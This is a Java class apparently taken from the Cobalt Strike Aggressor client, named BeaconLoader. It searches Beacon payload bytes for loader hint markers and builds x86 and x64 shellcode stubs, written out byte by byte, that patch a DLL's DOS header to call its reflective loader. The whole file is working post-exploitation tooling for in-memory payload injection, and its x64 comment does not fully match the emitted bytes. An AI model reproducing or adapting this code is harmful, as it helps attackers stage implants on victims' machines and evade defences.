package pe;

import aggressor.AggressorClient;
import aggressor.DataUtils;
import common.AssertUtils;
import common.CommonUtils;
import common.Packer;

public class BeaconLoader {
    public static boolean hasLoaderHint(AggressorClient aggressorClient, byte[] var1, String var2) {
        return DataUtils.getProfile(aggressorClient.getData()).option(".stage.smartinject") && hasLoaderHintX(var1, var2);
    }

    public static boolean hasLoaderHintX(byte[] var0, String var1) {
        return var0.length > 4096 && getLoaderHint(var0, var1, "GetModuleHandleA") >= 0 && getLoaderHint(var0, var1, "GetProcAddress") >= 0;
    }

    public static int getLoaderHint(byte[] var0, String arch, String var2) {
        AssertUtils.TestSetValue(arch, "x86, x64");
        AssertUtils.TestSetValue(var2, "GetProcAddress, GetModuleHandleA");
        int var3 = -1;
        if ("x86".equals(arch)) {
            if ("GetModuleHandleA".equals(var2)) {
                var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("ÔAAAA"), 1024, var0.length) + 1;
                if (var3 == 0) {
                    var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("qWvK"), 1024, var0.length);
                }
            } else if ("GetProcAddress".equals(var2)) {
                var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("ØBBBB"), 1024, var0.length) + 1;
                if (var3 == 0) {
                    var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("KvWq"), 1024, var0.length);
                }
            }
        } else if ("x64".equals(arch)) {
            if ("GetModuleHandleA".equals(var2)) {
                var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("AAAAAAAA"), 1024, var0.length);
                if (var3 < 0) {
                    var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("QWVKQWVK"), 1024, var0.length);
                }
            } else if ("GetProcAddress".equals(var2)) {
                var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("BBBBBBBB"), 1024, var0.length);
                if (var3 < 0) {
                    var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("KVWQKVWQ"), 1024, var0.length);
                }
            }
        }

        return var3;
    }

    public static byte[] getDOSHeaderPatchX86(byte[] magic, int entrypoint) {
        return getDOSHeaderPatchX86(magic, entrypoint, 1453503984);
    }

    /*
    https://github.com/WBGlIl/ReflectiveDLL_Patch/blob/master/ReflectiveDLL_Patch.py
    ##############################x86
    b"\x4D"
    b"\x5A"
    b"\xE8\x00\x00\x00\x00"
    b"\x5B"
    b"\x52"
    b"\x45"
    b"\x55"
    b"\x89\xE5"
    b"\x81\xC3" + offset_file +
    b"\xFF\xD3"

    # 4d                 dec ebp
    # 5a                 pop edx
    # e8 00 00 00 00     call 0
    # 5b                 pop ebx
    # 52                 push edx
    # 45                 inc ebp
    # 55                 push ebp
    # 89 e5              mov ebp,esp
    # 81 c3              add ebx, xxxx offset to ReflectiveLoader
    # ff d3              call ebx
    ##############################
    */
    public static byte[] getDOSHeaderPatchX86(byte[] magic, int var1, int var2) {
        Packer packer = new Packer();
        packer.little();
        packer.append(magic);
        packer.addByte(232);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(91);
        packer.addByte(137);
        packer.addByte(223);
        packer.addByte(85);
        packer.addByte(137);
        packer.addByte(229);
        packer.addByte(129);
        packer.addByte(195);
        packer.addInt(var1 - (5 + magic.length));
        packer.addByte(255);
        packer.addByte(211);
        packer.addByte(104);
        packer.addInt(var2);
        packer.addByte(104);
        packer.addByte(4);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(87);
        packer.addByte(255);
        packer.addByte(208);
        return packer.getBytes();
    }


    public static byte[] getDOSHeaderPatchX64(byte[] magic, int offset) {
        return getDOSHeaderPatchX64(magic, offset, 1453503984);
    }

    /*
    https://github.com/WBGlIl/ReflectiveDLL_Patch/blob/master/ReflectiveDLL_Patch.py
    ##############################x64
    b"\x4D\x5A"
    b"\x41\x52"
    b"\x55"
    b"\x48\x89\xE5"
    b"\xe8\x00\x00\x00\x00"
    b"\x5b"
    b"\x48\x81\xC3" + offset_file +
    b"\xFF\xD3"

    # 41 5a                   pop    r10
    # 41 52                   push   r10
    # 55                      push   rbp
    # 48 89 e5                mov    rbp, rsp
    # 48 83 ec 20             sub    rsp, 0x20
    # e8 00 00 00 00          call   0
    # 5b                      pop    rbx
    # 48 81 c3 37 04 00 00    add    rbx, 0x437
    # ff d3                   call   rbx
    ##############################
    */
    public static byte[] getDOSHeaderPatchX64(byte[] magic, int offset, int entrypoint) {
        Packer packer = new Packer();
        packer.little();
        packer.append(magic);
        packer.addByte(85);
        packer.addByte(72);
        packer.addByte(137);
        packer.addByte(229);
        packer.addByte(72);
        packer.addByte(129);
        packer.addByte(236);
        packer.addByte(32);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(72);
        packer.addByte(141);
        packer.addByte(29);
        packer.addInt(-18 - magic.length);
        packer.addByte(72);
        packer.addByte(137);
        packer.addByte(223);
        packer.addByte(72);
        packer.addByte(129);
        packer.addByte(195);
        packer.addInt(offset);
        packer.addByte(255);
        packer.addByte(211);
        packer.addByte(65);
        packer.addByte(184);
        packer.addInt(entrypoint);
        packer.addByte(104);
        packer.addByte(4);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(90);
        packer.addByte(72);
        packer.addByte(137);
        packer.addByte(249);
        packer.addByte(255);
        packer.addByte(208);
        return packer.getBytes();
    }
}
